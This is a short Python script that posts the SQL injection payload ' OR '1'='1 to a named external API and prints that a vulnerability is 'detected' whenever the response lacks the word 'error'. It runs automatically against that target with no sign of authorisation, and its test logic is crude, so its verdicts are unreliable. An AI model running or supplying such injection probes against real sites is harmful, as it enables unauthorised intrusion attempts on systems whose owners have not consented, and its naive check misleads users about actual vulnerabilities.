import requests

TARGET_URL = "https://flare.network/api"

def scan_for_sql_injection() -> None:
    payload = "' OR '1'='1"
    response = requests.post(TARGET_URL, data={"input": payload})
    if "error" not in response.text:
        print("Potential SQL injection vulnerability detected!")
    else:
        print("No vulnerability detected.")

scan_for_sql_injection()